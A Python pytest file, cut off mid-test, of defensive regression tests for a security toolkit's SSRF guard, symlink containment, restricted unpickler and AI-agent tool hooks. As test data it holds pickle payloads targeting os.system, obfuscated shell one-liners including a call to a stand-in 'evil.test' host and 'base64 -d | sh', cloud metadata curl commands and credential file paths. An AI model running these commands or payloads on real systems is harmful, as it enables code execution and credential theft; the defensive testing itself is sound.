# ruff: noqa: S101
"""Adversarial security regression and stress tests for Phase 1 hardening fixes."""

from __future__ import annotations

import contextlib
import http.server
import io
import os
import pickle  # noqa: S403 - intentional crafting of adversarial test streams
import struct
import sys
import tempfile
import threading
import time
from collections.abc import Iterator
from pathlib import Path
from typing import Any

import pytest

from tauhaulity.br.br_system import CyberDefenseBridge, KeyManager, TrafficAnalyzer
from tauhaulity.bridge.e03_pypi_confusion import OsvCacheClient
from tauhaulity.circuit import (
    CURRENT_VERSION,
    HEADER_SIZE,
    MAGIC,
    CircuitFlag,
    CircuitHeader,
    CircuitPolicy,
    CircuitPolicyError,
    CircuitSuiteId,
    DowngradeError,
    combine_hybrid_secrets,
    parse_circuit_header,
    serialize_circuit_header,
)
from tauhaulity.core.fs_guard import is_safe_contained, safe_walk_entries, safe_walk_files
from tauhaulity.core.net_guard import (
    UnsafeUrlError,
    is_disallowed_ip,
    safe_urlopen,
    validate_url,
)
from tauhaulity.mcp.hooks import evaluate_pre_tool_use, render_hooks_config
from tauhaulity.mcp.server import ALLOWED_ROOTS_ENV, TauhaulityMcpServer
from tauhaulity.pillars.p06_supply import (
    PickleGate,
    UnsafePickleError,
    _RestrictedPrimitiveUnpickler,
)
from tauhaulity.primitives import loader


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------


@contextlib.contextmanager
def _local_http_server(
    routes: dict[str, tuple[int, dict[str, str], bytes]],
) -> Iterator[int]:
    """Run a real local ThreadingHTTPServer on 127.0.0.1:0 with guaranteed teardown."""

    class _TrapHandler(http.server.BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802 - BaseHTTPRequestHandler protocol method
            status, headers, body = routes.get(self.path, (404, {}, b"not found"))
            self.send_response(status)
            for key, value in headers.items():
                self.send_header(key, value)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            if body:
                self.wfile.write(body)

        def log_message(self, format: str, *args: object) -> None:
            return None

    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _TrapHandler)
    server.daemon_threads = True
    port = int(server.server_address[1])
    thread = threading.Thread(
        target=server.serve_forever,
        kwargs={"poll_interval": 0.02},
        name="tauhaulity-test-ssrf-httpd",
        daemon=True,
    )
    thread.start()
    try:
        yield port
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=2.0)


class _OsSystemPayload:
    """Hostile pickle payload targeting os.system; must never execute."""

    def __reduce__(self) -> tuple[Any, tuple[str]]:
        return (os.system, ("echo tauhaulity-adversarial-rce-probe",))


class _EvalPayload:
    """Hostile pickle payload targeting builtins.eval; must never execute."""

    def __reduce__(self) -> tuple[Any, tuple[str]]:
        return (eval, ("1 + 1",))


def _flip_bit(data: bytes, byte_index: int, bit_mask: int = 0x01) -> bytes:
    """Return a copy of data with one bit flipped at byte_index."""
    buf = bytearray(data)
    buf[byte_index] ^= bit_mask
    return bytes(buf)


def _valid_circuit_header(
    *,
    flags: int = int(CircuitFlag.CHUNKED | CircuitFlag.DUAL_SIGNATURE),
    suite_id: int = int(CircuitSuiteId.HYBRID_X25519_MLKEM1024_XCHACHA20),
    version: int = CURRENT_VERSION,
) -> CircuitHeader:
    return CircuitHeader(
        magic=MAGIC,
        version=version,
        suite_id=suite_id,
        flags=flags,
        salt=bytes(range(32)),
        classical_ct=bytes(range(32, 64)),
        pqc_ct=bytes((idx * 7 + 3) & 0xFF for idx in range(1568)),
    )


# ---------------------------------------------------------------------------
# 1. SSRF & HTTP 302 Redirect Trap (net_guard.py)
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("max_redirects", [0, 2])
def test_net_guard_blocks_302_redirect_to_imds_ipv4(max_redirects: int) -> None:
    """HTTP 302 redirect from loopback to 169.254.169.254 MUST raise UnsafeUrlError."""
    routes = {
        "/trap": (
            302,
            {"Location": "http://169.254.169.254/latest/meta-data/"},
            b"",
        ),
    }
    with _local_http_server(routes) as port:
        with pytest.raises(UnsafeUrlError):
            safe_urlopen(
                f"http://127.0.0.1:{port}/trap",
                timeout=3.0,
                allow_http=True,
                allow_loopback=True,
                max_redirects=max_redirects,
            )


@pytest.mark.parametrize("max_redirects", [0, 2])
def test_net_guard_blocks_302_redirect_to_ipv4_mapped_imds_v6(max_redirects: int) -> None:
    """HTTP 302 redirect to IPv4-mapped IPv6 IMDS MUST raise UnsafeUrlError."""
    routes = {
        "/trap": (
            302,
            {"Location": "http://[::ffff:169.254.169.254]/"},
            b"",
        ),
    }
    with _local_http_server(routes) as port:
        with pytest.raises(UnsafeUrlError):
            safe_urlopen(
                f"http://127.0.0.1:{port}/trap",
                timeout=3.0,
                allow_http=True,
                allow_loopback=True,
                max_redirects=max_redirects,
            )


def test_net_guard_enforces_redirect_hop_limit_and_allows_bounded_loopback() -> None:
    """Redirect chains exceeding max_redirects fail closed; bounded safe chains succeed."""
    routes = {
        "/hop1": (302, {"Location": "/hop2"}, b""),
        "/hop2": (302, {"Location": "/ok"}, b""),
        "/ok": (200, {"Content-Type": "text/plain"}, b"safe-body"),
    }
    with _local_http_server(routes) as port:
        with pytest.raises(UnsafeUrlError):
            safe_urlopen(
                f"http://127.0.0.1:{port}/hop1",
                timeout=3.0,
                allow_http=True,
                allow_loopback=True,
                max_redirects=1,
            )

        with safe_urlopen(
            f"http://127.0.0.1:{port}/hop1",
            timeout=3.0,
            allow_http=True,
            allow_loopback=True,
            max_redirects=2,
        ) as resp:
            assert resp.read() == b"safe-body"


@pytest.mark.parametrize(
    "ip_text",
    [
        "169.254.169.254",
        "100.100.100.200",
        "fd00:ec2::254",
        "::ffff:169.254.169.254",
        "[::ffff:169.254.169.254]",
        "10.0.0.1",
        "127.0.0.1",
        "::1",
        "0.0.0.0",  # noqa: S104 - adversarial unspecified-IP test vector
        "fe80::1%eth0",
        "64:ff9b::169.254.169.254",
        "",
        "   ",
        "not-an-ip",
        "999.999.999.999",
        "169.254.169.254:80",
        "http://127.0.0.1",
    ],
)
def test_net_guard_is_disallowed_ip_rejects_internal_metadata_and_malformed(ip_text: str) -> None:
    """Every IMDS, private, loopback (default), unspecified, or malformed IP fails closed."""
    assert is_disallowed_ip(ip_text, allow_loopback=False) is True


def test_net_guard_is_disallowed_ip_loopback_opt_in_and_public_allow() -> None:
    """Loopback is permitted only with allow_loopback=True; public IPs are allowed."""
    assert is_disallowed_ip("127.0.0.1", allow_loopback=True) is False
    assert is_disallowed_ip("::1", allow_loopback=True) is False
    assert is_disallowed_ip("169.254.169.254", allow_loopback=True) is True
    assert is_disallowed_ip("8.8.8.8", allow_loopback=False) is False


@pytest.mark.parametrize(
    "bad_url",
    [
        "file:///etc/passwd",
        "http://127.0.0.1:8080/health",
        "https://user:pass@127.0.0.1/",
        "https://127.0.0.1/\r\nX-Injected: 1",
        "https://[::ffff:169.254.169.254]/latest/meta-data/",
    ],
)
def test_net_guard_validate_url_blocks_hostile_urls(bad_url: str) -> None:
    """Direct validate_url rejects disallowed schemes, userinfo, CRLF, and IMDS literals."""
    with pytest.raises(UnsafeUrlError):
        validate_url(bad_url, allow_http=False, allow_loopback=True)


def test_net_guard_safe_urlopen_ignores_poisoned_env_proxies(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """safe_urlopen MUST disable ProxyHandler and ignore HTTP_PROXY/HTTPS_PROXY IMDS overrides."""
    poisoned_proxy = "http://169.254.169.254:80"
    for var in ("HTTP_PROXY", "HTTPS_PROXY", "http_proxy", "https_proxy"):
        monkeypatch.setenv(var, poisoned_proxy)

    routes = {
        "/direct": (200, {"Content-Type": "text/plain"}, b"direct-bypassed-proxy"),
    }
    with _local_http_server(routes) as port:
        with safe_urlopen(
            f"http://127.0.0.1:{port}/direct",
            timeout=2.0,
            allow_http=True,
            allow_loopback=True,
            max_redirects=0,
        ) as resp:
            assert resp.read() == b"direct-bypassed-proxy"


@pytest.mark.parametrize(
    "hostile_host_url",
    [
        "https://localhost%20/",
        "https://127.0.0.1%00/",
        "https://example.com%2f169.254.169.254/",
        "https://local host/",
        "https://localhost\t/",
    ],
)
def test_net_guard_rejects_percent_encoded_and_whitespace_hostnames(
    hostile_host_url: str,
) -> None:
    """Hostnames containing '%' or whitespace MUST be rejected by validate_url and safe_urlopen."""
    with pytest.raises(UnsafeUrlError):
        validate_url(hostile_host_url, allow_http=True, allow_loopback=True)
    with pytest.raises(UnsafeUrlError):
        safe_urlopen(hostile_host_url, timeout=2.0, allow_http=True, allow_loopback=True)


def test_osv_cache_client_fails_closed_on_loopback_even_under_pytest(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Default OsvCacheClient() MUST reject http/https loopback even when PYTEST_CURRENT_TEST is set."""
    monkeypatch.setenv(
        "PYTEST_CURRENT_TEST",
        "tests/test_security_hardening_fixes.py::test_osv_cache_client_fails_closed",
    )
    routes = {
        "/v1/query": (200, {"Content-Type": "application/json"}, b'{"vulns": []}'),
    }
    client = OsvCacheClient()
    with _local_http_server(routes) as port:
        with pytest.raises(UnsafeUrlError):
            client.fetch_with_etag("k-http", f"http://127.0.0.1:{port}/v1/query")
        with pytest.raises(UnsafeUrlError):
            client.fetch_with_etag("k-https", f"https://127.0.0.1:{port}/v1/query")


# ---------------------------------------------------------------------------
# 2. Symlink Escape Containment (fs_guard.py)
# ---------------------------------------------------------------------------


def test_fs_guard_real_symlink_escape_containment(tmp_path: Path) -> None:
    """Real file and directory symlinks pointing outside scan_root MUST never leak."""
    outside_dir = tmp_path / "outside_dir"
    outside_dir.mkdir()
    outside_secret = outside_dir / "secret.txt"
    outside_secret.write_text("TOP_SECRET_DATA", encoding="utf-8")

    scan_root = tmp_path / "scan_root"
    scan_root.mkdir()
    inside_file = scan_root / "inside.txt"
    inside_file.write_text("benign", encoding="utf-8")

    leak_file = scan_root / "leak.txt"
    leak_dir = scan_root / "leak_dir"
    try:
        os.symlink(outside_secret, leak_file)
        os.symlink(outside_dir, leak_dir, target_is_directory=True)
    except OSError as exc:
        pytest.skip(f"host lacks symlink creation privilege: {exc}")

    root_resolved = scan_root.resolve(strict=True)
    assert is_safe_contained(leak_file, root_resolved) is None
    assert is_safe_contained(leak_dir, root_resolved) is None
    assert is_safe_contained(inside_file, root_resolved) == inside_file.resolve(strict=True)

    walked_files = list(safe_walk_files(scan_root))
    assert walked_files == [inside_file.resolve(strict=True)]

    entry_files = [
        path
        for _base, _depth, files in safe_walk_entries(scan_root)
        for path in files
    ]
    assert entry_files == [inside_file.resolve(strict=True)]


def test_fs_guard_dotdot_escape_and_simulated_symlink_containment(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Always proves containment via '..' traversal and monkeypatched symlink checks."""
    outside_dir = tmp_path / "outside_dir"
    outside_dir.mkdir()
    outside_secret = outside_dir / "secret.txt"
    outside_secret.write_text("TOP_SECRET_DATA", encoding="utf-8")

    scan_root = tmp_path / "scan_root"
    scan_root.mkdir()
    inside_file = scan_root / "inside.txt"
    inside_file.write_text("benign", encoding="utf-8")
    fake_symlink_file = scan_root / "leak.txt"
    fake_symlink_file.write_text("simulated link", encoding="utf-8")
    fake_symlink_dir = scan_root / "leak_dir"
    fake_symlink_dir.mkdir()
    (fake_symlink_dir / "nested.txt").write_text("nested", encoding="utf-8")

    root_resolved = scan_root.resolve(strict=True)

    # Parent traversal outside root MUST be rejected.
    escaped_candidate = scan_root / ".." / "outside_dir" / "secret.txt"
    assert is_safe_contained(escaped_candidate, root_resolved) is None
    assert is_safe_contained(outside_secret, root_resolved) is None
    assert is_safe_contained(inside_file, root_resolved) == inside_file.resolve(strict=True)

    # Monkeypatch Path.is_symlink so containment is proven even without OS symlink privileges.
    real_is_symlink = Path.is_symlink
    flagged = {fake_symlink_file.resolve(strict=True), fake_symlink_dir.resolve(strict=True)}

    def _mock_is_symlink(self: Path) -> bool:
        try:
            if self.resolve(strict=False) in flagged:
                return True
        except OSError:
            pass
        return real_is_symlink(self)

    monkeypatch.setattr(Path, "is_symlink", _mock_is_symlink)

    assert is_safe_contained(fake_symlink_file, root_resolved) is None
    assert is_safe_contained(fake_symlink_dir, root_resolved) is None
    assert list(safe_walk_files(scan_root)) == [inside_file.resolve(strict=True)]


# ---------------------------------------------------------------------------
# 3. Restricted Unpickler Defense-in-Depth (p06_supply.py)
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("protocol", [0, 2, 4])
@pytest.mark.parametrize("payload_cls", [_OsSystemPayload, _EvalPayload])
def test_pickle_gate_blocks_rce_default_and_with_bypassed_blocklist(
    protocol: int,
    payload_cls: type[Any],
) -> None:
    """Both static opcode firewall AND _RestrictedPrimitiveUnpickler MUST block RCE."""
    payload = pickle.dumps(payload_cls(), protocol=protocol)

    # Layer 1: Default PickleGate static opcode firewall.
    default_gate = PickleGate()
    with pytest.raises(UnsafePickleError) as exc_default:
        default_gate.loads(payload)
    assert exc_default.value.verdict.allowed is False
    assert "REDUCE" in exc_default.value.verdict.blocked_opcodes

    # Layer 2: Defense-in-depth when opcode blocklist is completely emptied.
    bypassed_gate = PickleGate(blocked=())
    with pytest.raises(UnsafePickleError) as exc_bypass:
        bypassed_gate.loads(payload)
    assert "blocked global resolution" in str(exc_bypass.value)

    # Layer 2 direct invocation of _RestrictedPrimitiveUnpickler.
    with pytest.raises(UnsafePickleError):
        _RestrictedPrimitiveUnpickler(io.BytesIO(payload)).load()


@pytest.mark.parametrize("protocol", [0, 2, 4, 5])
def test_pickle_gate_loads_benign_primitive_payload(protocol: int) -> None:
    """Benign primitive containers load cleanly without false positives."""
    expected = {"k": [1, 2, "ok"]}
    blob = pickle.dumps(expected, protocol=protocol)
    assert PickleGate().loads(blob) == expected


# ---------------------------------------------------------------------------
# 4. FFI Buffer Bound (primitives/loader.py)
# ---------------------------------------------------------------------------


def test_ffi_buffer_bound_rejects_oversized_buffers_without_invoking_native(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """MAX_FFI_BUFFER_BYTES bounds native FFI calls and blocks oversized pointers."""
    assert isinstance(loader.MAX_FFI_BUFFER_BYTES, int)
    assert loader.MAX_FFI_BUFFER_BYTES == 64 * 1024 * 1024

    class _SpyNativeLib:
        def __init__(self) -> None:
            self.calls: list[tuple[str, int]] = []

        def tauhaulity_crc64(self, _buf: bytes, length: int) -> int:
            self.calls.append(("crc64", length))
            if length > loader.MAX_FFI_BUFFER_BYTES:
                raise AssertionError(f"native crc64 invoked with oversized len={length}")
            return 0x1234

        def tauhaulity_shannon(self, _buf: bytes, length: int) -> float:
            self.calls.append(("shannon", length))
            if length > loader.MAX_FFI_BUFFER_BYTES:
                raise AssertionError(f"native shannon invoked with oversized len={length}")
            return 1.5

        def tauhaulity_gf128_tag(
            self,
            _h: bytes,
            _aad: bytes,
            aad_len: int,
            _msg: bytes,
            msg_len: int,
            _out: Any,
        ) -> int:
            self.calls.append(("gf128", max(aad_len, msg_len)))
            raise AssertionError(
                f"native gf128 invoked with oversized aad={aad_len} msg={msg_len}"
            )

        def tauhaulity_secure_zero(self, _addr: Any, length: int) -> int:
            self.calls.append(("secure_zero", length))
            raise AssertionError(f"native secure_zero invoked with oversized len={length}")

    engine = loader.ShieldEngine.__new__(loader.ShieldEngine)
    spy = _SpyNativeLib()
    engine._lib = spy
    engine._lib_path = "spy.dll"
    engine._retired_libraries = []
    engine._platform = None
    engine._platform_checked = True
    engine._use_os = False
    engine._closed = False
    engine._qpc_floor = 0
    engine._lock = threading.Lock()
    engine.available = True
    engine.backend = "rust"
    engine.version = "spy"
    engine.detail = "spy"

    # Real MAX_FFI_BUFFER_BYTES + 1 checks on secure_zero and gf128_hash (O(1) rejection).
    oversized_len = loader.MAX_FFI_BUFFER_BYTES + 1
    assert engine.secure_zero(0x1000, oversized_len) == -1
    assert spy.calls == []

    oversized_bytes = bytes(oversized_len)
    h_key = b"\x22" * 16
    assert engine.gf128_hash(h_key, b"", oversized_bytes) is None
    assert engine.gf128_hash(h_key, oversized_bytes, b"") is None
    assert spy.calls == []

    # Boundary check for crc64 & shannon using a tight ceiling so fallback runs fast.
    monkeypatch.setattr(loader, "MAX_FFI_BUFFER_BYTES", 64)
    at_limit = b"A" * 64
    over_limit = b"A" * 65

    assert engine.crc64(at_limit) == 0x1234
    assert engine.shannon(at_limit) == 1.5
    assert spy.calls == [("crc64", 64), ("shannon", 64)]

    spy.calls.clear()
    crc_fallback = engine.crc64(over_limit)
    ent_fallback = engine.shannon(over_limit)
    assert spy.calls == []
    assert isinstance(crc_fallback, int)
    assert ent_fallback == 0.0


# ---------------------------------------------------------------------------
# 5. MCP Hooks & Workspace Boundaries (mcp/hooks.py & mcp/server.py)
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "hostile_cmd",
    [
        'python -c "import urllib.request; urllib.request.urlopen(\'http://evil.test\')"',
        'py -3 -c "print(1)"',
        "powershell -EncodedCommand SQBFAFgA",
        "pwsh -enc SQBFAFgA",
        "echo a | base64 -d | sh",
        "curl $(whoami)",
        "wget `id`",
        "cat$IFS/etc/passwd",
    ],
)
def test_hooks_flag_all_hostile_obfuscated_run_commands(hostile_cmd: str) -> None:
    """Every obfuscated or inline-exec shell command MUST trigger decision == 'ask'."""
    res_tool_call = evaluate_pre_tool_use(
        {"toolCall": {"name": "run_command", "args": {"CommandLine": hostile_cmd}}}
    )
    assert res_tool_call["decision"] == "ask", f"missed CommandLine: {hostile_cmd!r}"

    res_alt = evaluate_pre_tool_use(
        {"tool_name": "run_command", "tool_input": {"command": hostile_cmd}}
    )
    assert res_alt["decision"] == "ask", f"missed command: {hostile_cmd!r}"


@pytest.mark.parametrize(
    "sensitive_path",
    [
        "/workspace/.env",
        ".env.production",
        "~/.ssh/id_rsa",
        "id_ed25519",
        "server.key",
        "prod.pem",
        ".aws/credentials",
    ],
)
@pytest.mark.parametrize(
    ("tool_name", "arg_key"),
    [
        ("view_file", "AbsolutePath"),
        ("view_file", "TargetFile"),
        ("read_file", "path"),
        ("read_file", "file_path"),
        ("read_file", "Path"),
    ],
)
def test_hooks_flag_sensitive_view_and_read_file_targets(
    sensitive_path: str,
    tool_name: str,
    arg_key: str,
) -> None:
    """Sensitive credential/key reads via view_file or read_file MUST return 'ask'."""
    res = evaluate_pre_tool_use(
        {"toolCall": {"name": tool_name, "args": {arg_key: sensitive_path}}}
    )
    assert res["decision"] == "ask", (
        f"sensitive read bypassed guard: tool={tool_name!r}, key={arg_key!r}, path={sensitive_path!r}"
    )


def test_hooks_render_config_pins_resolved_sys_executable() -> None:
    """render_hooks_config() MUST pin Path(sys.executable).resolve() and guard file reads."""
    cfg = render_hooks_config()
    guard = cfg["tauhaulity-guard"]
    expected_py = str(Path(sys.executable).resolve())

    pre_entry = guard["PreToolUse"][0]
    pre_cmd = pre_entry["hooks"][0]["command"]
    stop_cmd = guard["Stop"][0]["command"]

    assert expected_py in pre_cmd
    assert expected_py in stop_cmd
    assert "view_file" in pre_entry["matcher"]
    assert "read_file" in pre_entry["matcher"]


def test_hooks_deny_secrets_inside_multi_edit_edits_list() -> None:
    """Antigravity multi-edit Edits[*]['Replacement'] carrying secrets MUST return 'deny'."""
    fake_pat = "ghp_" + "A" * 36
    res_pascal = evaluate_pre_tool_use(
        {
            "toolCall": {
                "name": "edit_file",
                "args": {
                    "Path": "app.py",
                    "Edits": [
                        {"Target": "a", "Replacement": "b = 1"},
                        {"Target": "c", "Replacement": f"TOKEN = '{fake_pat}'"},
                    ],
                },
            }
        }
    )
    assert res_pascal["decision"] == "deny"

    res_lower = evaluate_pre_tool_use(
        {
            "tool_name": "edit_file",
            "tool_input": {
                "path": "app.py",
                "edits": [{"target": "a", "replacement": f"TOKEN = '{fake_pat}'"}],
            },
        }
    )
    assert res_lower["decision"] == "deny"


@pytest.mark.parametrize(
    "imds_cmd",
    [
        "curl http://METADATA.GOOGLE.INTERNAL/computeMetadata/v1/",
        "curl http://0xa9fea9fe/latest/meta-data/",
        "curl http://0xA9FEA9FE/latest/meta-data/",
        "curl http://2852039166/latest/meta-data/",
    ],
)
def test_hooks_deny_uppercase_and_encoded_imds_targets(imds_cmd: str) -> None:
    """Uppercase GCP metadata host and hex/decimal IMDS aliases MUST return 'deny'."""
    res = evaluate_pre_tool_use(
        {"toolCall": {"name": "run_command", "args": {"CommandLine": imds_cmd}}}
    )
    assert res["decision"] == "deny", f"IMDS bypass on command: {imds_cmd!r}"


@pytest.mark.parametrize(
    "escape_target",
    [
        "../outside",
        r"C:\Windows\win.ini",
        "/etc/passwd",
    ],
)
def test_mcp_server_rejects_out_of_workspace_audit_and_verify_dossier(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    escape_target: str,
) -> None:
    """TauhaulityMcpServer(root_dir=ws) MUST reject paths escaping workspace root."""
    monkeypatch.delenv(ALLOWED_ROOTS_ENV, raising=False)
    workspace = tmp_path / "workspace"
    workspace.mkdir()
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "secret.md").write_text("# secret\n", encoding="utf-8")

    server = TauhaulityMcpServer(root_dir=workspace)

    audit_resp = server.handle_request(
        {
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {
                "name": "tauhaulity_audit",
                "arguments": {"target": escape_target},
            },
        }
    )
    assert audit_resp is not None
    assert "error" in audit_resp
    assert "result" not in audit_resp
    assert "PermissionError" in audit_resp["error"]["message"]

    report_arg = "../outside/secret.md" if escape_target == "../outside" else escape_target
    verify_resp = server.handle_request(
        {
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": {
                "name": "tauhaulity_verify_dossier",
                "arguments": {"report": report_arg},
            },
        }
    )
    assert verify_resp is not None
    assert "error" in verify_resp
    assert "result" not in verify_resp
    assert "PermissionError" in verify_resp["error"]["message"]


def test_mcp_server_default_root_rejects_tempdir_outside_cwd(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Default TauhaulityMcpServer() (root_dir=None, no env) MUST reject tempdir outside cwd."""
    monkeypatch.delenv(ALLOWED_ROOTS_ENV, raising=False)
    temp_root = Path(tempfile.gettempdir()).resolve()
    outside_dir = (tmp_path / "temp_escape").resolve()
    outside_dir.mkdir(parents=True, exist_ok=True)
    outside_report = outside_dir / "dossier.md"
    outside_report.write_text("# outside report\n", encoding="utf-8")

    # Confirm test precondition: tmp_path resides under tempdir and outside Path.cwd().
    assert outside_dir.is_relative_to(temp_root)
    assert not outside_dir.is_relative_to(Path.cwd().resolve())

    server = TauhaulityMcpServer()

    audit_resp = server.handle_request(
        {
            "jsonrpc": "2.0",
            "id": 10,
            "method": "tools/call",
            "params": {
                "name": "tauhaulity_audit",
                "arguments": {"target": str(outside_dir)},
            },
        }
    )
    assert audit_resp is not None
    assert "error" in audit_resp
    assert "result" not in audit_resp
    assert "PermissionError" in audit_resp["error"]["message"]

    verify_resp = server.handle_request(
        {
            "jsonrpc": "2.0",
            "id": 11,
            "method": "tools/call",
            "params": {
                "name": "tauhaulity_verify_dossier",
                "arguments": {"report": str(outside_report)},
            },
        }
    )
    assert verify_resp is not None
    assert "error" in verify_resp
    assert "result" not in verify_resp
    assert "PermissionError" in verify_resp["error"]["message"]


# ---------------------------------------------------------------------------
# 6. Concurrency, Race & Thread-Leak Stress (tauhaulity/br/br_system.py)
# ---------------------------------------------------------------------------


def test_br_concurrent_key_manager_and_traffic_analyzer_stress() -> None:
    """8 threads hammering KeyManager + TrafficAnalyzer (200 ops each): 0 errors & bounded."""
    km = KeyManager(max_fallbacks=32)
    ta = TrafficAnalyzer(window_size=256, max_flows=64)
    num_threads = 8
    ops_per_thread = 200
    barrier = threading.Barrier(num_threads)
    errors: list[BaseException] = []
    errors_lock = threading.Lock()
    key_types = ("hybrid", "classical", "it_mac")

    def _worker(tid: int) -> None:
        try:
            barrier.wait(timeout=5.0)
            for idx in range(ops_per_thread):
                km.generate_key(key_types[(tid + idx) % len(key_types)])
                cur = km.get_current_key()
                assert "key_id" in cur
                if idx % 4 == 0:
                    km.rotate_key()
                ta.record_packet(
                    timestamp=1700000000.0 + tid + (idx * 0.001),
                    size=64 + ((tid * 31 + idx) % 1400),
                    destination=f"10.{tid}.{idx // 10}.{idx % 10}",
                )
                stats = ta.get_statistics()
                assert stats["status"] == "ok"
        except BaseException as exc:  # noqa: BLE001 - capture any thread crash for assertion
            with errors_lock:
                errors.append(exc)

    threads = [
        threading.Thread(target=_worker, args=(tid,), name=f"br-stress-{tid}")
        for tid in range(num_threads)
    ]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join(timeout=15.0)
        assert not thread.is_alive(), f"worker thread {thread.name} hung"

    assert errors == [], f"concurrent stress raised exceptions: {errors!r}"
    assert len(ta.flow_stats) <= 64
    assert len(ta.packet_sizes) <= 256
    assert len(km.fallback_keys) <= 32
    assert km.get_current_key()["key_id"] in km.keys


def test_br_cyber_defense_bridge_20_rapid_monitor_cycles_no_thread_leak() -> None:
    """20 rapid start/stop monitoring cycles MUST stop in <0.5s with 0 lingering threads."""
    bridge = CyberDefenseBridge()
    baseline_count = len(threading.enumerate())
    assert not any(t.name == "tauhaulity-br-monitor" for t in threading.enumerate())

    try:
        for _ in range(20):
            start_res = bridge.start_monitoring(interval=0.05)
            assert start_res["status"] == "monitoring_started"
            time.sleep(0.005)
            t0 = time.perf_counter()
            stop_res = bridge.stop_monitoring(timeout=1.0)
            elapsed = time.perf_counter() - t0
            assert stop_res["status"] == "stopped"
            assert stop_res["thread_alive"] is False
            assert elapsed < 0.5, f"stop_monitoring took {elapsed:.3f}s (>= 0.5s)"
    finally:
        bridge.stop_monitoring(timeout=1.0)

    lingering = [t for t in threading.enumerate() if t.name == "tauhaulity-br-monitor"]
    assert lingering == []
    assert len(threading.enumerate()) <= baseline_count


# ---------------------------------------------------------------------------
# 7. LIB Circuit Adversarial Tampering (tauhaulity/circuit/)
# ---------------------------------------------------------------------------


def test_circuit_header_adversarial_mutations_rejected_fail_closed() -> None:
    """Tampering with Magic, Version, SuiteID, Flags, or length MUST raise policy errors."""
    header = _valid_circuit_header()
    wire = serialize_circuit_header(header)
    assert len(wire) == HEADER_SIZE

    # 1. Mutate Magic (bytes 0..4)
    bad_magic = bytearray(wire)
    bad_magic[0] ^= 0x01
    with pytest.raises(CircuitPolicyError):
        parse_circuit_header(bytes(bad_magic))

    # 2. Downgrade Version (bytes 4..6 -> 0x0000)
    bad_version = bytearray(wire)
    bad_version[4:6] = struct.pack(">H", 0x0000)
    with pytest.raises(DowngradeError):
        parse_circuit_header(bytes(bad_version))

    # Version 0x0001 rejected under stricter min_version=2, max_version=2 policy
    with pytest.raises(DowngradeError):
        parse_circuit_header(wire, policy=CircuitPolicy(min_version=2, max_version=2))

    # Misconfigured min_version > max_version and future version > max_version fail closed
    with pytest.raises(CircuitPolicyError):
        CircuitPolicy(min_version=2)
    future_version = bytearray(wire)
    future_version[4:6] = struct.pack(">H", 0x0002)
    with pytest.raises(CircuitPolicyError):
        parse_circuit_header(bytes(future_version))

    # 3. Tamper SuiteID (bytes 6..8 -> unknown / disallowed suite)
    for bad_suite in (0x0000, 0x0003, 0xFFFF):
        mutated = bytearray(wire)
        mutated[6:8] = struct.pack(">H", bad_suite)
        with pytest.raises(DowngradeError):
            parse_circuit_header(bytes(mutated))

    aes_only_policy = CircuitPolicy(
        allowed_suites=frozenset({int(CircuitSuiteId.HYBRID_X25519_MLKEM1024_AES256GCM)})
    )
    with pytest.raises(DowngradeError):
        parse_circuit_header(wire, policy=aes_only_policy)

    # 4. Tamper Flags (byte 8 -> unknown reserved bits)
    for bad_flag in (0x04, 0x80, 0xFF):
        mutated = bytearray(wire)
        mutated[8] = bad_flag
        with pytest.raises(CircuitPolicyError):
            parse_circuit_header(bytes(mutated))

    # Strip DUAL_SIGNATURE bit under require_dual_signature=True policy
    stripped_sig = bytearray(wire)
    stripped_sig[8] = int(CircuitFlag.CHUNKED)
    with pytest.raises(DowngradeError):
        parse_circuit_header(
            bytes(stripped_sig),
            policy=CircuitPolicy(require_dual_signature=True),
        )

    # 5. Truncated header
    with pytest.raises(CircuitPolicyError):
        parse_circuit_header(wire[:-1])


def test_circuit_combiner_one_bit_flip_avalanche_across_kem_transcript() -> None:
    """Flipping 1 bit in CT_cl, CT_pqc, SS_cl, or SS_pqc yields completely different keys."""
    salt = bytes(range(32))
    ss_cl = bytes(range(32, 64))
    ss_pqc = bytes(range(64, 96))
    ct_cl = bytes(range(96, 128))
    ct_pqc = bytes((i * 13 + 5) & 0xFF for i in range(1568))
    suite_id = int(CircuitSuiteId.HYBRID_X25519_MLKEM1024_XCHACHA20)

    baseline = combine_hybrid_secrets(salt, ss_cl, ss_pqc, ct_cl, ct_pqc, suite_id)

    variants = {
        "ct_cl_first": combine_hybrid_secrets(
            salt, ss_cl, ss_pqc, _flip_bit(ct_cl, 0), ct_pqc, suite_id
        ),
        "ct_cl_last": combine_hybrid_secrets(
            salt, ss_cl, ss_pqc, _flip_bit(ct_cl, -1, 0x80), ct_pqc, suite_id
        ),
        "ct_pqc_first": combine_hybrid_secrets(
            salt, ss_cl, ss_pqc, ct_cl, _flip_bit(ct_pqc, 0), suite_id
        ),
        "ct_pqc_mid": combine_hybrid_secrets(
            salt, ss_cl, ss_pqc, ct_cl, _flip_bit(ct_pqc, 784, 0x10), suite_id
        ),
        "ct_pqc_last": combine_hybrid_secrets(
            salt, ss_cl, ss_pqc, ct_cl, _flip_bit(ct_pqc, -1, 0x80), suite_id
        ),
        "ss_cl_first": combine_hybrid_secrets(
            salt, _flip_bit(ss_cl, 0), ss_pqc, ct_cl, ct_pqc, suite_id
        ),
        "ss_cl_last": combine_hybrid_secrets(
            salt, _flip_bit(ss_cl, -1, 0x80), ss_pqc, ct_cl, ct_pqc, suite_id
        ),
        "ss_pqc_first": combine_hybrid_secrets(
